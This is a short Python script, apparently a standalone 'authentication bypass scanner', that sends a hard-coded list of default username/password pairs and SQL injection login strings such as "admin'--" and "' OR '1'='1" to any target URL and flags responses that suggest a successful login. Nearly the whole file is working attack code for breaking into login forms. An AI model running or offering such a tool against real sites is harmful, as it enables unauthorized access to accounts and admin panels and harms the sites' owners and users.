#!/usr/bin/env python3
import requests
from urllib.parse import urljoin

def scan(target_url):
    print(f"\n🔍 Authentication Bypass Scanner - Testing: {target_url}")
    print("=" * 60)
    
    # Common bypass techniques
    bypass_payloads = [
        {'username': 'admin', 'password': 'admin'},
        {'username': 'administrator', 'password': 'administrator'},
        {'username': 'admin', 'password': 'password'},
        {'username': 'admin', 'password': '123456'},
        {'username': 'root', 'password': 'root'},
        {'username': 'test', 'password': 'test'},
        {'username': "admin'--", 'password': 'anything'},
        {'username': "admin'/*", 'password': 'anything'},
        {'username': 'admin', 'password': "' OR '1'='1"},
    ]
    
    print("🎯 Testing common credential combinations...")
    
    for i, payload in enumerate(bypass_payloads, 1):
        print(f"[{i}/{len(bypass_payloads)}] Testing: {payload['username']}")
        
        try:
            # Try POST request (common for login forms)
            response = requests.post(target_url, data=payload, timeout=10, allow_redirects=False)
            
            # Check for successful authentication indicators
            if response.status_code in [200, 302, 301]:
                if any(indicator in response.text.lower() for indicator in 
                       ['welcome', 'dashboard', 'logout', 'profile', 'admin panel']):
                    print(f"🚨 POTENTIAL BYPASS FOUND!")
                    print(f"   Username: {payload['username']}")
                    print(f"   Password: {payload['password']}")
                    print(f"   Response Code: {response.status_code}")
                
                elif response.status_code in [302, 301]:
                    location = response.headers.get('Location', '')
                    if 'dashboard' in location.lower() or 'admin' in location.lower():
                        print(f"🚨 POTENTIAL BYPASS FOUND (Redirect)!")
                        print(f"   Username: {payload['username']}")
                        print(f"   Password: {payload['password']}")
                        print(f"   Redirect to: {location}")
        
        except requests.exceptions.RequestException as e:
            print(f"❌ Error testing credentials: {e}")
    
    print(f"\n📊 Authentication bypass scan complete")
